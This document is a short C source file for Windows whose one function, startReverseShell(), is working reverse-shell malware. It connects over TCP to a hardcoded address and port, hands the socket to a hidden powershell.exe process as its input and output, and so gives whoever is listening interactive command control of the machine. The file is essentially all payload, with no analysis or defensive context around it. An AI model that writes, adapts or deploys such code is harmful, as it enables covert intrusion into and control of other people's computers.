#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

WSADATA wsaData;
SOCKET Winsock;
struct sockaddr_in hax; 
char ip_addr[16] = "192.168.1.25"; 
char port[6] = "7777";            

STARTUPINFO si;
PROCESS_INFORMATION pi;


int startReverseShell(){
    WSAStartup(MAKEWORD(2, 2), &wsaData);
    Winsock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    struct hostent *host; 
    host = gethostbyname(ip_addr);
    strcpy_s(ip_addr, 16, inet_ntoa(*((struct in_addr *)host->h_addr)));

    hax.sin_family = AF_INET;
    hax.sin_port = htons(atoi(port));
    hax.sin_addr.s_addr = inet_addr(ip_addr);

    WSAConnect(Winsock, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; 
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)Winsock;

    TCHAR ps[255] = TEXT("powershell.exe");
    CreateProcessA(NULL, ps, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    return EXIT_SUCCESS;
}